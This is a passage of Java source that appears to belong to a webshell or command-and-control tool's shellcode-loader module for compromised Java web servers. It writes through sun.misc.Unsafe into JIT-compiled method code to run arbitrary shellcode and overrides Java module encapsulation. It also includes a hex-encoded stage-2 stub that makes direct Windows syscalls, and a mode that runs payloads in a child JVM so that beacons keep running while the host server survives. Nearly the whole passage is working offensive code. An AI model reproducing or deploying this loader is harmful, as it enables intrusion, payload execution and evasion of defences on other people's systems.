                if (hijacked) { pl(nano + fCE, oCE); pl(nano + fIE, oIE); }              // un-hijack System.nanoTime
                for (int i = 0; i < orig.length; i++) pb(markerAddr + i, orig[i]);     // and put the carrier's code back
            }
            log(log, "invoke returned " + ret);
            long status = (ret instanceof Long) ? ((Long) ret).longValue() : -1;

            // 8. collect output: outBuf protocol + captured stdout/stderr
            long outLen = gl(outBuf + 8); if (outLen < 0 || outLen > outCap) outLen = Math.min(Math.max(outLen, 0), outCap);
            long capTotal = gl(params + 0x60), capStatus = gl(params + 0x68);
            boolean captured = gl(params + 0x58) != 0;
            int capLen = (int) Math.min(capTotal, fileCap);
            byte[] outBytes = (int) outLen > 0 ? readBytes(outBuf + 16, (int) outLen) : new byte[0];
            byte[] capBytes = captured && capLen > 0 ? readBytes(fileBuf, capLen) : new byte[0];
            try { mFree.invoke(U, Long.valueOf(outBuf)); mFree.invoke(U, Long.valueOf(fileBuf)); } catch (Exception e) { }
            log(log, "outLen=" + outLen + " stdout=" + capTotal + " status=0x" + Long.toHexString(capStatus) + " captured=" + captured);

            StringBuilder out = new StringBuilder("returned=0x" + Long.toHexString(status)
                    + " trampolineAt=0x" + Long.toHexString(markerAddr)
                    + " mode=" + (oop ? "oop" : "meta") + (comp ? "/compressed" : "")
                    + " jdk=" + System.getProperty("java.version") + (cmd == null ? " in=" + (hexIn ? "hex" : "bytes") : " cmd=" + cmd) + " len=" + shellcode.length
                    + " out=" + outLen + " stdout=" + (captured ? String.valueOf(capTotal) : "-"));
            if (captured) {
                if (capTotal > 0) {
                    out.append(capTotal > fileCap ? " (truncated to " + fileCap + ")" : "").append("\n----- stdout -----\n").append(render(capBytes));
                    if (capBytes.length > 0 && capBytes[capBytes.length - 1] != '\n') out.append('\n');
                }
            } else if (capture) {
                out.append("\nstdout capture unavailable: NtCreateFile status=0x").append(Long.toHexString(capStatus));
            }
            if (outLen > 0) out.append("----- out (").append(outLen).append(" bytes) -----\n").append(render(outBytes));
            if (dbg) out.append("\n").append(new String(log.toByteArray(), "UTF-8"));
            return out.toString().getBytes("UTF-8");
        } finally {
            closeBase();
        }
        }
    }

    /** A brand-new NativeMethodAccessorImpl for the method (sun.reflect on JDK 6-8, jdk.internal.reflect on 9+; the
     *  latter is not exported, but openBase() makes us a java.base member for setAccessible). Built directly rather than
     *  through ReflectionFactory, which would hand out a bytecode accessor under -Dsun.reflect.noInflation=true. */
    private Object newNativeAccessor(Method nm, ByteArrayOutputStream log) throws Exception {
        String[] names = { "sun.reflect.NativeMethodAccessorImpl", "jdk.internal.reflect.NativeMethodAccessorImpl" };
        for (int i = 0; i < names.length; i++) {
            Class<?> c;
            try { c = Class.forName(names[i]); } catch (ClassNotFoundException e) { continue; }
            java.lang.reflect.Constructor<?> ctor = c.getDeclaredConstructor(Method.class);
            ctor.setAccessible(true);
            log(log, "native accessor " + names[i]);
            return ctor.newInstance(new Object[]{nm});
        }
        throw new IllegalStateException("no NativeMethodAccessorImpl class");
    }
    /** the accessor's public `invoke(Object, Object[])` through its MethodAccessor interface (sun.reflect / jdk.internal.reflect) */
    private Method accessorInvoke(Object acc) throws Exception {
        for (Class<?> k = acc.getClass(); k != null; k = k.getSuperclass()) {      // the interface may sit on a superclass
            Class<?>[] ifaces = k.getInterfaces();
            for (int i = 0; i < ifaces.length; i++) {
                if (!ifaces[i].getSimpleName().equals("MethodAccessor")) continue;
                Method m = ifaces[i].getMethod("invoke", Object.class, Object[].class);
                m.setAccessible(true);
                return m;
            }
        }
        throw new IllegalStateException("no MethodAccessor interface");
    }

    // ---------------- Method* lookup ----------------
    /** JDK 6-8: java.lang.reflect.Method.slot indexes InstanceKlass._methods. JDK 9+: decode ConstMethod -> ConstantPool -> Symbol.
     *  Returns 0 when not found. */
    private long findMethod(Method reflected, long ik, String name, ByteArrayOutputStream log, boolean forceSymbol, boolean forceSlot) throws Exception {
        // JDK 9+: symbol lookup (setAccessible on Method.slot would print "illegal reflective access" warnings there).
        boolean useSlot = !hasModules(); if (forceSymbol) useSlot = false; if (forceSlot) useSlot = true;
        if (useSlot) {
            Field slotF;
            try { slotF = Method.class.getDeclaredField("slot"); } catch (NoSuchFieldException e) { slotF = null; }
            if (slotF != null) {
                slotF.setAccessible(true);
                int slot = slotF.getInt(reflected);
                if (slot >= 0 && slot < methodsLen) {
                    long m = methodAt(slot);
                    log(log, name + " slot=" + slot + " Method*=0x" + Long.toHexString(m) + " name=" + methodName(m));
                    return m;
                }
            }
        }
        return findMethodByName(ik, name, log);
    }
    private boolean hasModules() {
        try { Class.class.getMethod("getModule"); return true; } catch (NoSuchMethodException e) { return false; }
    }

    /** Symbol decoding (JDK 9+): ConstMethod._name_index -> ConstantPool slot -> Symbol*. HotSpot stores every constant
     *  pool entry as one machine word right behind the ConstantPool header (base() = this + sizeof(ConstantPool)). Neither that
     *  header size (0x50 on 8, 0x48 on 17) nor the data offset of the tags Array<u1> (4 or 8) are in gHotSpotVMStructs, so
     *  both are derived per JVM WITHOUT ever dereferencing an unvalidated pointer: a (tagsData, header) pair is accepted only
     *  if (nearly) every method's name entry is tagged JVM_CONSTANT_Utf8 and its slot holds an 8-aligned non-null word, i.e.
     *  looks exactly like a Symbol*; afterwards only entries that are tagged Utf8 are followed. */
    private long cpHdr = -1, tagsData = -1, cpLenOff, tagsOff; private boolean symLenHigh;
    private int symLen(long s) throws Exception { return symLenHigh ? (gi(s + symLenOff) >>> 16) & 0xFFFF : gs(s + symLenOff); }
    private long constMethodOf(long m) throws Exception { return gl(m + fCM); }     // wide in both modes (C++ member)
    private long cpOf(long cm) throws Exception { return gl(cm + cpOff); }

    private void calibratePool(long cp) throws Exception {
        if (cpHdr >= 0) return;
        int len = gi(cp + cpLenOff);
        long tags = gl(cp + tagsOff);
        if (len <= 1 || len > 0x10000) throw new IllegalStateException("bad constant pool length " + len);
        int n = 0; int[] idxs = new int[methodsLen];
        for (int i = 0; i < methodsLen; i++) {
            long m = methodAt(i); if (m == 0 || (m & 7) != 0) continue;
            long cm = constMethodOf(m); if (cm == 0 || (cm & 7) != 0) continue;
            int idx = gs(cm + nameIdxOff); if (idx <= 0 || idx >= len - 8) continue;
            idxs[n++] = idx;
        }
        long bestD = -1, bestH = -1; int bestCount = -1;
        for (long d = 4; d <= 8; d += 4) {
            for (long h = 0x30; h <= 0x60; h += 8) {
                int ok = 0;
                for (int i = 0; i < n; i++) {
                    if (gb(tags + d + idxs[i]) != 1) continue;
                    long s = gl(cp + h + 8L * idxs[i]);
                    if (s >= 0x100 && (s & 7) == 0) ok++;
                }
                if (ok > bestCount) { bestCount = ok; bestD = d; bestH = h; }
            }
        }
        if (n == 0 || bestCount * 10 < n * 9) throw new IllegalStateException("constant pool layout not resolved (" + bestCount + "/" + n + ")");
        cpHdr = bestH; tagsData = bestD;
        dbgLog("pool len=" + len + " hdr=0x" + Long.toHexString(cpHdr) + " tagsData=+" + tagsData + " names=" + bestCount + "/" + n);
    }
    /** decode a Method's name (meta mode only); "?" when not safely decodable */
    private String methodName(long m) throws Exception {
        if (oop || nameIdxOff < 0 || cpOff < 0 || symLenOff < 0 || symBodyOff < 0 || cpLenOff < 0 || tagsOff < 0) return "?";
        long cm = constMethodOf(m); if (cm == 0 || (cm & 7) != 0) return "?";
        long cp = cpOf(cm); if (cp == 0 || (cp & 7) != 0) return "?";
        try { calibratePool(cp); } catch (IllegalStateException e) { return "?"; }
        long tags = gl(cp + tagsOff);
        int idx = gs(cm + nameIdxOff);
        if (idx <= 0 || gb(tags + tagsData + idx) != 1) return "?";
        long s = gl(cp + cpHdr + 8L * idx);
        if (s < 0x100 || (s & 7) != 0) return "?";
        int len = symLen(s); if (len > 128) return "?";
        StringBuilder b = new StringBuilder();
        for (int i = 0; i < len; i++) b.append((char) gb(s + symBodyOff + i));
        return b.toString();
    }
    private long findMethodByName(long ik, String name, ByteArrayOutputStream log) throws Exception {
        if (oop || nameIdxOff < 0 || cpOff < 0 || symLenOff < 0 || symBodyOff < 0 || cpLenOff < 0 || tagsOff < 0) { log(log, "symbol fields missing"); return 0; }
        for (int i = 0; i < methodsLen; i++) {
            long m = methodAt(i);
            if (m == 0 || (m & 7) != 0) continue;
            long cm = constMethodOf(m); if (cm == 0 || (cm & 7) != 0) continue;
            long cp = cpOf(cm); if (cp == 0 || (cp & 7) != 0) continue;
            try { calibratePool(cp); } catch (IllegalStateException e) { log(log, e.getMessage()); return 0; }
            long tags = gl(cp + tagsOff);
            int idx = gs(cm + nameIdxOff);
            if (idx <= 0 || idx >= gi(cp + cpLenOff) || gb(tags + tagsData + idx) != 1) continue;   // only follow Utf8-tagged slots
            long s = gl(cp + cpHdr + 8L * idx);
            if (s < 0x100 || (s & 7) != 0) continue;
            int len = symLen(s);
            if (len != name.length()) continue;
            boolean eq = true;
            for (int k = 0; k < len && eq; k++) eq = gb(s + symBodyOff + k) == name.charAt(k);
            if (eq) { log(log, name + " found at method index " + i + " Method*=0x" + Long.toHexString(m) + " sym=0x" + Long.toHexString(s)); return m; }
        }
        log(log, name + " not found among " + methodsLen + " methods");
        return 0;
    }

    /** End of the executable/consts region of an nmethod: the smallest non-zero section offset (oops / metadata / scopes /
     *  dependencies / tables all follow the code). Writing past it would corrupt pointers the GC and the JIT iterate. */
    private long codeEndOf(long nm) throws Exception {
        String[] secs = { "_oops_offset", "_metadata_offset", "_scopes_data_offset", "_scopes_pcs_offset", "_dependencies_offset", "_handler_table_offset", "_nul_chk_table_offset", "_nmethod_end_offset" };
        long end = Long.MAX_VALUE;
        for (int i = 0; i < secs.length; i++) {
            long off = vmStruct("nmethod", secs[i]);
            if (off < 0) continue;
            long v = u32(gi(nm + off));
            if (v > 0 && v < end) end = v;
        }
        return end == Long.MAX_VALUE ? 0 : nm + end;
    }
    private long findMarker(long m, long codeHi, ByteArrayOutputStream log) throws Exception {
        long code = gl(m + fCode);
        long entry = gl(m + fCE);
        log(log, "_code=0x" + Long.toHexString(code) + " entry=0x" + Long.toHexString(entry));
        if (code == 0) return 0;
        // scan FORWARD only from the compiled entry: the imm64 sits in the first instructions, and pages before/after the
        // nmethod may be uncommitted CodeCache (reading them crashes the VM)
        long limit = entry + 0x200; if (limit > codeHi) limit = codeHi;
        for (long p = entry; p + 8 <= limit; p++) if (gl(p) == MARKER) return p;
        return 0;
    }

    // ---------------- JDK 16+ strong encapsulation ----------------
    private Object savedModule;
    private void openBase() {
        try {
            Class.class.getMethod("getModule");
        } catch (NoSuchMethodException noModules) { return; }
        try {
            Field moduleField = Class.class.getDeclaredField("module");
            long off = ((Long) mFieldOffset.invoke(U, moduleField)).longValue();
            Object javaBase = Class.class.getMethod("getModule").invoke(String.class, (Object[]) null);
            Method getObj = UC.getMethod("getObject", Object.class, long.class);
            Method putObj = UC.getMethod("putObject", Object.class, long.class, Object.class);
            savedModule = getObj.invoke(U, new Object[]{JvmShellcodeModule.class, Long.valueOf(off)});
            putObj.invoke(U, new Object[]{JvmShellcodeModule.class, Long.valueOf(off), javaBase});
        } catch (Throwable t) { savedModule = null; }
    }
    private void closeBase() {
        if (savedModule == null) return;
        try {
            Field moduleField = Class.class.getDeclaredField("module");
            long off = ((Long) mFieldOffset.invoke(U, moduleField)).longValue();
            UC.getMethod("putObject", Object.class, long.class, Object.class).invoke(U, new Object[]{JvmShellcodeModule.class, Long.valueOf(off), savedModule});
        } catch (Throwable t) { }
        savedModule = null;
    }

    // ---------------- stage 2 / output helpers ----------------
    /** keystone-assembled stub that runs inside the RWX page (see sc/asm_stage2.py); 0x11111111/0x22222222/0x33333333 mark the
     *  `mov eax, SSN` spots for NtCreateFile / NtReadFile / NtClose. The payload sits right behind it. */
    private static final String STAGE2_HEX = "5355565741544155415641574881ec0801000048894424604d31e4488b442460488b40084885c00f84c1000000488d8c248000000048c7c29f0113004c8b4424604d8b40084c8d4c247048c74424280000000048c74424300201000048c74424380000000048c74424400200000048c74424486010000048c74424500000000048c7442458000000004989cab8111111110f054c8b5c2460498943684885c0754d4c8ba424800000006548a16000000000000000488b4020488b5020488b48284c8b40304c8b4c2460498949484d894150498951704d8961584c8960284c8960304c8b5c246049c74378010000004c8b5c246048c7054c02000000000000c7057202000000000000498b83900000004885c07457488d15e5feffff48891530020000490393a00000004889152a020000488d1548000000488915240200004889e24889152202000031d265488b52304889151c020000b901000000488d157e010000ffd0488905df010000488b4424604889c1488b10488d0505020000ffd048894424684c8b5c2460498b83980000004885c07419488b0dae0100004885c9740dffd048c7059c010000000000004c8b5c246049c7437802000000833db801000000741148c7442468adde000049c74378030000004d85e40f84e90000006548a16000000000000000488b40204c8b4c2460498b4948498b51504d8b417048894828488950304c894020498b7138498b79404831db4885ff0f84930000004989fd4981fd00000100760749c7c5000001004c89e14831d24d31c04d31c9488d442470488944242848897424304c896c2438488d842488000000488944244048c74424480000000048899c24880000004989cab8222222220f054c8b5c2460498943684989437c49ff83880000004885c0751f488b442478498983800000004885c0740e4801c64829c74801c3e964ffffff4c8b5c246049895b604c89e14989cab8333333330f05488b4424684881c408010000415f415e415d415c5f5e5d5bc331d265488b5230483b15840000007557488b11488b52104c8b05540000004c39c272444c8b05500000004c39c27338488b51084c8b05480000004c8982f80000004c8b05420000004c89829800000048c74278adde0000c7053900000001000000b8ffffffffc331c0c30000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000";
    private static byte[] buildStage2(long ssnCreate, long ssnRead, long ssnClose) {
        byte[] s = hexBytes(STAGE2_HEX);
        patch(s, new int[]{0xB8, 0x11, 0x11, 0x11, 0x11}, ssnCreate);
        patch(s, new int[]{0xB8, 0x22, 0x22, 0x22, 0x22}, ssnRead);
        patch(s, new int[]{0xB8, 0x33, 0x33, 0x33, 0x33}, ssnClose);
        return s;
    }
    private static void patch(byte[] code, int[] pat, long imm32) {
        for (int i = 0; i + pat.length <= code.length; i++) {
            int k = 0;
            while (k < pat.length && (code[i + k] & 0xFF) == pat[k]) k++;
            if (k == pat.length) { for (int j = 0; j < 4; j++) code[i + 1 + j] = (byte) ((imm32 >>> (8 * j)) & 0xFF); return; }
        }
    }
    private static byte[] hexBytes(String hex) {
        byte[] b = new byte[hex.length() / 2];
        for (int i = 0; i < b.length; i++) b[i] = (byte) Integer.parseInt(hex.substring(2 * i, 2 * i + 2), 16);
        return b;
    }
    private long buildUtf16(String text) throws Exception {
        char[] cs = text.toCharArray();
        long buf = alloc(cs.length * 2 + 2);                                   // malloc memory is NOT zeroed: write the NUL
        for (int i = 0; i < cs.length; i++) { pb(buf + 2 * i, cs[i] & 0xFF); pb(buf + 2 * i + 1, cs[i] >> 8); }
        pb(buf + 2 * cs.length, 0); pb(buf + 2 * cs.length + 1, 0);
        return buf;
    }
    private long alloc(long n) throws Exception { return ((Long) mAlloc.invoke(U, Long.valueOf(n))).longValue(); }
    private byte[] readBytes(long addr, int len) throws Exception {
        byte[] b = new byte[len];
        for (int i = 0; i < len; i++) b[i] = (byte) gb(addr + i);
        return b;
    }
    /** OBJECT_ATTRIBUTES -> UNICODE_STRING -> NT path "\??\<java.io.tmpdir>\gsl<rand>.tmp" for the stdout capture file */
    private long buildTempFileAttributes() throws Exception {
        String dir = System.getProperty("java.io.tmpdir");
        if (dir == null || dir.length() < 3 || dir.charAt(1) != ':') dir = System.getenv("SystemRoot") + "\\Temp";
        dir = dir.replace('/', '\\'); if (!dir.endsWith("\\")) dir += "\\";
        char[] cs = ("\\??\\" + dir + "gsl" + Long.toHexString(System.nanoTime()) + ".tmp").toCharArray();
        long path = alloc(cs.length * 2 + 2);
        for (int i = 0; i < cs.length; i++) { pb(path + 2 * i, cs[i] & 0xFF); pb(path + 2 * i + 1, cs[i] >> 8); }
        long us = alloc(16);
        pl(us, ((long) (cs.length * 2) & 0xFFFF) | (((long) (cs.length * 2 + 2) & 0xFFFF) << 16)); pl(us + 8, path);
        long oa = alloc(48);
        pl(oa, 0x30); pl(oa + 8, 0); pl(oa + 0x10, us); pl(oa + 0x18, 0x40); pl(oa + 0x20, 0); pl(oa + 0x28, 0);
        return oa;
    }
    /** payload output -> text (UTF-16LE when it looks like it, UTF-8 if strict-valid, else platform ANSI); binary -> hex */
    private static String render(byte[] b) {
        if (b.length == 0) return "";
        // UTF-16LE: first char ASCII (b[1]==0), even length, every high byte 0 (ASCII) or a CJK/BMP high byte
        boolean u16 = b.length >= 4 && (b.length & 1) == 0 && (b[1] & 0xFF) == 0 && textByte(b[0] & 0xFF);
        if (u16) {
            int ok = 0;
            for (int i = 1; i < b.length; i += 2) { int hi = b[i] & 0xFF; if (hi == 0 || (hi >= 0x30 && hi <= 0x9F)) ok++; }
            u16 = ok * 10 >= (b.length / 2) * 9;
        }
        if (u16) { try { return stripNul(new String(b, "UTF-16LE")); } catch (Exception e) { } }
        int end = b.length;
        while (end > 0 && b[end - 1] == 0) end--;                           // tools writing NUL-terminated strings
        if (end == 0) return "";
        int printable = 0;
        for (int i = 0; i < end; i++) if (textByte(b[i] & 0xFF)) printable++;
        if (printable * 10 < end * 9) {
            StringBuilder sb = new StringBuilder("hex:");
            for (int i = 0; i < Math.min(end, 8192); i++) sb.append(Integer.toHexString((b[i] & 0xF0) >> 4)).append(Integer.toHexString(b[i] & 0x0F));
            if (end > 8192) sb.append("...(").append(end).append(" bytes)");
            return sb.toString();
        }
        try {
            java.nio.ByteBuffer bb = java.nio.ByteBuffer.wrap(b, 0, end);
            java.nio.charset.CharsetDecoder dec = java.nio.charset.Charset.forName("UTF-8").newDecoder();
            dec.onMalformedInput(java.nio.charset.CodingErrorAction.REPORT).onUnmappableCharacter(java.nio.charset.CodingErrorAction.REPORT);
            return dec.decode(bb).toString();
        } catch (Exception e) {
            try { return new String(b, 0, end, "UTF-16LE"); } catch (Exception e2) { return new String(b, 0, end); }
        }
    }
    private static String stripNul(String s) { int e = s.length(); while (e > 0 && s.charAt(e - 1) == '\0') e--; return s.substring(0, e); }
    private static boolean textByte(int c) { return c == 9 || c == 10 || c == 13 || (c >= 0x20 && c != 0x7F); }

    // ---------------- PE / syscall helpers ----------------
    static void emit(ByteArrayOutputStream c, int... b) { for (int x : b) c.write(x); }
    static void emitLe(ByteArrayOutputStream c, long v) { for (int i = 0; i < 8; i++) c.write((int) (v >>> (8 * i)) & 0xFF); }

    static String jvmDll() { return System.getProperty("java.home") + "/bin/server/jvm.dll"; }
    static long peExportFileOrNull(String dll, String name) { try { return peExportFile(dll, name); } catch (IllegalStateException e) { return -1; } }
    /** Read an export RVA from the on-disk PE (robust: the file is always mapped consistently; the in-memory image
     *  layout differs for .data-heavy sections). Caller adds the runtime base. */
    static long peExportFile(String dll, String name) {
        try {
            java.io.RandomAccessFile raf = new java.io.RandomAccessFile(dll, "r");
            byte[] d = new byte[(int) raf.length()]; raf.readFully(d); raf.close();
            int e = read32(d, 0x3c); int nsec = read16(d, e + 6) & 0xFFFF; int optsz = read16(d, e + 20) & 0xFFFF;
            int opt = e + 24; int ddir = opt + 112; int expRva = read32(d, ddir);
            if (expRva == 0) throw new IllegalStateException("no exports");
            int so = opt + optsz; int[] sva = new int[nsec], srp = new int[nsec], srs = new int[nsec];
            for (int i = 0; i < nsec; i++) { int s = so + i * 40; sva[i] = read32(d, s + 12); srp[i] = read32(d, s + 20); srs[i] = read32(d, s + 16); }
            int eo = rva2off(expRva, sva, srp, srs); int nn = read32(d, eo + 24); int names = read32(d, eo + 32); int ords = read32(d, eo + 36); int funcs = read32(d, eo + 28);
            int no = rva2off(names, sva, srp, srs), oo = rva2off(ords, sva, srp, srs), fo = rva2off(funcs, sva, srp, srs);
            int nl = name.length();
            for (int i = 0; i < nn; i++) {
                int nr = rva2off(read32(d, no + i * 4), sva, srp, srs);
                int k = 0; while (k < nl && d[nr + k] == (byte) name.charAt(k)) k++;
                if (k == nl && d[nr + k] == 0) { int ord = read16(d, oo + i * 2) & 0xFFFF; return u32(read32(d, fo + ord * 4)); }
            }
            throw new IllegalStateException("export " + name);
        } catch (IllegalStateException e) { throw e; } catch (Exception e) { throw new IllegalStateException("pe: " + e); }
    }
    static int read32(byte[] d, int o) { return d[o] & 0xFF | (d[o + 1] & 0xFF) << 8 | (d[o + 2] & 0xFF) << 16 | (d[o + 3] & 0xFF) << 24; }
    static int read16(byte[] d, int o) { return d[o] & 0xFF | (d[o + 1] & 0xFF) << 8; }
    static int rva2off(int rva, int[] va, int[] rp, int[] rs) { for (int i = 0; i < va.length; i++) if (rva >= va[i] && rva < va[i] + Math.max(rs[i], 1)) return rva - va[i] + rp[i]; return -1; }

    private String cstr(long p) throws Exception { StringBuilder b = new StringBuilder(); for (int i = 0; i < 128; i++) { int ch = gb(p + i); if (ch == 0) break; b.append((char) ch); } return b.toString(); }
    private long peExportMem(long base, String name) throws Exception {
        int e_lfanew = gi(base + 0x3c); long opt = base + e_lfanew + 24;
        long exp = base + u32(gi(opt + 112));
        int nn = gi(exp + 24); long names = base + u32(gi(exp + 32)), ords = base + u32(gi(exp + 36)), funcs = base + u32(gi(exp + 28));
        for (int i = 0; i < nn; i++) if (cstr(base + u32(gi(names + i * 4L))).equals(name)) return base + u32(gi(funcs + (gi(ords + i * 2L) & 0xFFFF) * 4L));
        throw new IllegalStateException("export " + name);
    }
    /** jvm.dll IAT -> kernel32!GetProcAddress -> kernel32 base -> kernel32 IAT -> ntdll (NtClose) -> ntdll base */
    private long findNtdll(long jvm) throws Exception {
        int e_lfanew = gi(jvm + 0x3c); long opt = jvm + e_lfanew + 24;
        long imp = jvm + u32(gi(opt + 120));
        long k32fn = 0;
        for (int d = 0; d < 64; d++) {
            long ds = imp + d * 20L; long nr = u32(gi(ds + 12)); if (nr == 0) break;
            if (!cstr(jvm + nr).toLowerCase().contains("kernel32")) continue;
            long ilt = jvm + u32(gi(ds)), iat = jvm + u32(gi(ds + 16));
            for (int k = 0; k < 600; k++) {
                long o = gl(ilt + k * 8L); if (o == 0) break; if ((o & (1L << 63)) != 0) continue;
                if (cstr(jvm + (o & 0x7FFFFFFFL) + 2).equals("GetProcAddress")) { k32fn = gl(iat + k * 8L); break; }
            }
            if (k32fn != 0) break;
        }
        if (k32fn == 0) throw new IllegalStateException("kernel32 IAT");
        long k32 = mzBase(k32fn); k32Base = k32;
        long imp2 = k32 + u32(gi(k32 + gi(k32 + 0x3c) + 24 + 120));
        for (int d = 0; d < 64; d++) {
            long ds = imp2 + d * 20L; long nr = u32(gi(ds + 12)); if (nr == 0) break;
            if (!cstr(k32 + nr).toLowerCase().contains("ntdll")) continue;
            long ilt = k32 + u32(gi(ds)), iat = k32 + u32(gi(ds + 16));
            for (int k = 0; k < 2000; k++) {
                long o = gl(ilt + k * 8L); if (o == 0) break; if ((o & (1L << 63)) != 0) continue;
                if (cstr(k32 + (o & 0x7FFFFFFFL) + 2).equals("NtClose")) return mzBase(gl(iat + k * 8L));
            }
        }
        throw new IllegalStateException("ntdll not found");
    }
    private long mzBase(long addr) throws Exception {
        long p = addr & ~0xFFFFL;
        for (int i = 0; i < 512; i++, p -= 0x10000L) if (gb(p) == 'M' && gb(p + 1) == 'Z') return p;
        throw new IllegalStateException("MZ base for 0x" + Long.toHexString(addr));
    }
    private long readSsn(long ntdll, String name) throws Exception {
        long fn = ntdll + peExportFile(System.getenv("SystemRoot") + "/System32/ntdll.dll", name);
        return u32(gi(fn + 4));
    }

    // ---------------- child-JVM isolation mode ----------------
    /**
     * Write the bundled runner jar to %TEMP%, start a CHILD java.exe, feed it the shellcode hex on stdin and collect its
     * stdout. The child (ChildRunner) loads this same class and runs execute() there, so an ExitProcess / wild write /
     * crash in the shellcode kills only the child; the parent JVM (and the web container) stays alive.
     *
     * Params (all optional except childjar, supplied by the ShellcodeLoader plugin):
     *   childjar   byte[]  runner jar (normally received from the client plugin's assets/childrunner.jar)
     *   shellcode  hex text (or raw bytes) - what the child will execute
     *   childtimeout ms, default 20000; childkill "1" = terminate the child when the timeout expires
     * Default on timeout is to LEAVE the child running (a beacon/infinite payload is a legitimate case); report it.
     */
    private byte[] executeInChildJvm(byte[] jarBytes, ByteArrayOutputStream log) throws Exception {
        String hex;
        Object sv = this.parameterMap.get("shellcode");
        if (sv instanceof byte[]) {
            byte[] raw = (byte[]) sv;
            boolean printable = true;                       // the payload transport delivers string params as byte[]:
            for (int i = 0; i < raw.length; i++) {          // hex TEXT stays text; raw binary gets hex-encoded
                int c = raw[i] & 0xFF;
                if (c < 0x20 || c > 0x7E) { printable = false; break; }
            }
            hex = printable ? new String(raw, "US-ASCII") : toHex(raw);
        } else {
            hex = getString("shellcode");
        }
        if (hex == null) hex = "";
        hex = hex.trim();

        String tmp = System.getProperty("java.io.tmpdir");
        if (tmp == null || tmp.length() == 0) tmp = System.getenv("TEMP");
        File jar = new File(tmp, "gslc" + Long.toHexString(System.nanoTime()) + ".jar");
        FileOutputStream fo = new FileOutputStream(jar);
        try { fo.write(jarBytes); } finally { try { fo.close(); } catch (Exception e) { } }

        String javaExe = System.getProperty("java.home") + File.separator + "bin" + File.separator + "java.exe";
        long timeout = 20000L;
        String ts = getString("childtimeout");
        if (ts != null) { try { timeout = Long.parseLong(ts.trim()); } catch (Exception e) { } }
        if (timeout <= 0) timeout = 20000L;
        boolean kill = "1".equals(getString("childkill"));
        boolean keep = "1".equals(getString("childkeep"));
        log(log, "child: jar=" + jar.getAbsolutePath() + " java=" + javaExe + " hexlen=" + hex.length() + " timeout=" + timeout + " kill=" + kill + " keep=" + keep);

        // stdout/stderr -> file (no pipe reader THREAD: this module must stay a single class file - the payload's
        // classloader only receives the bytes of JvmShellcodeModule.class, never an inner class)
        File outFile = new File(tmp, "gslo" + Long.toHexString(System.nanoTime()) + ".txt");
        Process p;
        InputStream childOut = null;                 // native stdout/stderr of the child (capture=0 in ChildRunner)
        ByteArrayOutputStream nativeOut = new ByteArrayOutputStream();
        try {
            boolean debugChild = getString("debug") != null;
            java.util.ArrayList al = new java.util.ArrayList();
            al.add(javaExe); al.add("-jar"); al.add(jar.getAbsolutePath());
            if (debugChild) al.add("debug");
            if (keep) al.add("keep");
            al.add("out=" + outFile.getAbsolutePath());     // runner writes its report here; no pipe reader thread
            String[] argv = (String[]) al.toArray(new String[al.size()]);
            ProcessBuilder pb = new ProcessBuilder(argv);
            pb.redirectErrorStream(true);
            p = pb.start();
            childOut = p.getInputStream();
        } catch (Throwable t) {
            try { jar.delete(); } catch (Exception ignore) { }
            return ("child-jvm: spawn failed: " + t).getBytes("UTF-8");
        }

        // shellcode hex -> child stdin (avoids the Windows command-line length limit for large payloads)
        try {
            OutputStream os = p.getOutputStream();
            os.write(hex.getBytes("US-ASCII")); os.flush(); os.close();
        } catch (Throwable t) { log(log, "child: stdin write failed: " + t); }

        byte[] sent = "[child-keepalive]".getBytes("US-ASCII");
        Integer code = null; boolean resultReady = false;
        long until = System.currentTimeMillis() + timeout;
        while (System.currentTimeMillis() < until) {
            drain(childOut, nativeOut);
            try { code = Integer.valueOf(p.exitValue()); } catch (IllegalThreadStateException e) { code = null; }
            if (code != null) break;
            if (indexOf(readAll(outFile), sent) >= 0) { resultReady = true; break; }
            try { Thread.sleep(50L); } catch (InterruptedException ie) { break; }
        }
        drain(childOut, nativeOut);
        if (code == null && kill) {
            try { p.destroy(); } catch (Throwable ignore) { }
            for (int i = 0; i < 40; i++) {
                try { code = Integer.valueOf(p.exitValue()); break; }
                catch (IllegalThreadStateException e) { try { Thread.sleep(50L); } catch (InterruptedException ie) { break; } }
            }
        }
        if (!keep) {                                     // a keepalive child keeps the jar open: leave it there
            for (int i = 0; i < 5 && jar.exists(); i++) {
                try { jar.delete(); } catch (Throwable ignore) { }
                if (jar.exists()) { try { Thread.sleep(100L); } catch (InterruptedException ie) { break; } }
            }
        }

        byte[] cur = readAll(outFile);
        int at = indexOf(cur, sent);
        byte[] o;
        if (at >= 0) { resultReady = true; o = new byte[at]; System.arraycopy(cur, 0, o, 0, at); } else o = cur;
        if (!keep) {
            for (int i = 0; i < 5 && outFile.exists(); i++) {
                try { outFile.delete(); } catch (Throwable ignore) { }
                if (outFile.exists()) { try { Thread.sleep(100L); } catch (InterruptedException ie) { break; } }
            }
        }
        ByteArrayOutputStream r = new ByteArrayOutputStream();
        if (code != null) r.write(("[child-jvm] exit=" + code.intValue() + " (parent jvm alive)\n").getBytes("UTF-8"));
        else if (resultReady) r.write("[child-jvm] child left running (keepalive; parent jvm alive)\n".getBytes("UTF-8"));
        else r.write("[child-jvm] still-running (left alive; parent jvm alive)\n".getBytes("UTF-8"));
        if (o.length == 0) r.write("(no output)\n".getBytes("UTF-8"));
        else r.write(o);
        if (nativeOut.size() > 0) {                      // peToShellcode/CRT 直接写子进程 stdout 的部分
            r.write("\n----- child stdout -----\n".getBytes("UTF-8"));
            r.write(nativeOut.toByteArray());
        }
        log(log, "child: " + (code != null ? "exit=" + code : (resultReady ? "keepalive" : "still running")) + " out=" + o.length);
        return r.toByteArray();
    }

    private static void drain(InputStream in, ByteArrayOutputStream out) {
        if (in == null) return;
        try {
            while (in.available() > 0) {
                int c = in.read();
                if (c < 0) break;
                out.write(c);
            }
        } catch (Throwable t) { }
    }

    private static byte[] readAll(File f) {
        if (!f.exists()) return new byte[0];
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        try {
            FileInputStream in = new FileInputStream(f);
            try { byte[] buf = new byte[8192]; int n; while ((n = in.read(buf)) > 0) b.write(buf, 0, n); }
            finally { try { in.close(); } catch (Exception e) { } }
        } catch (Throwable t) { }
        return b.toByteArray();
    }

    private static String toHex(byte[] b) {
        char[] d = "0123456789abcdef".toCharArray();
        StringBuilder sb = new StringBuilder(b.length * 2);
        for (int i = 0; i < b.length; i++) { sb.append(d[(b[i] >> 4) & 0xF]); sb.append(d[b[i] & 0xF]); }
        return sb.toString();
    }

    private static int indexOf(byte[] hay, byte[] needle) {
